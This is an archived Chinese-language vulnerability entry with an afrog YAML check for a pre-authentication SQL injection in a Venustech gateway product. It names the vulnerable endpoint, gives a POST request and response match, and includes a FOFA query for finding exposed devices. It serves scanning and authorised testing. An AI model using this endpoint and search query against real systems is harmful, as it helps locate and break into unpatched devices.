---
title: 'venustech-reportguide-sqli: 启明天钥安全网关前台 sql 注入'
cve: ''
severity: 高危
type: ''
vendor: 启明星辰
product: venustech-reportguide
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/venustech-reportguide-sqli.yaml
biupoc_url: https://poc.biu.life/ti/18PwMQRJr2lt2IabkB41wCb1skRgzmRwWVuISAkLJG5tl23kyHG3ArRzKoeIfCkx-wzvK9NUMWQTokTL0PgYEs4r7eqjFW-UULwKzxj1PJUQrrGTteo75QK86tRHK_GJ
references:
- https://github.com/zan8in/pocwiki/blob/main/%E5%A4%A9%E9%92%A5%E7%BD%91%E5%85%B3%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5.md
- https://www.hackjie.com/docs/3231.html
- https://github.com/zan8in/pocwiki
- https://www.cnblogs.com/dxmao/articles/17674294.html
---

# venustech-reportguide-sqli: 启明天钥安全网关前台 sql 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/18PwMQRJr2lt2IabkB41wCb1skRgzmRwWVuISAkLJG5tl23kyHG3ArRzKoeIfCkx-wzvK9NUMWQTokTL0PgYEs4r7eqjFW-UULwKzxj1PJUQrrGTteo75QK86tRHK_GJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：venustech-reportguide
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: app="启明星辰-天玥网络安全审计"

## PoC

```yaml
id: venustech-reportguide-sqli

info:
  name: 启明天钥安全网关前台 sql 注入
  author: zan8in
  severity: high
  verified: true
  description: |
    FOFA: app="启明星辰-天玥网络安全审计"
  tags: venustech,sqli
  created: 2023/09/03

rules:
  r0:
    request:
      method: POST
      path: /ops/index.php?c=Reportguide&a=checkrn
      body: |
       checkname=123&tagid=123
    expression: response.status == 200 && response.body.bcontains(b'"code":16')
expression: r0()
```

独立文件：[`pocs/2025/2025_venustech-reportguide-sqli-启明天钥安全网关前台-sql-注入.yaml`](../../pocs/2025/2025_venustech-reportguide-sqli-启明天钥安全网关前台-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/venustech-reportguide-sqli.yaml
- https://github.com/zan8in/pocwiki/blob/main/%E5%A4%A9%E9%92%A5%E7%BD%91%E5%85%B3%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5.md
- https://www.hackjie.com/docs/3231.html
- https://github.com/zan8in/pocwiki
- https://www.cnblogs.com/dxmao/articles/17674294.html
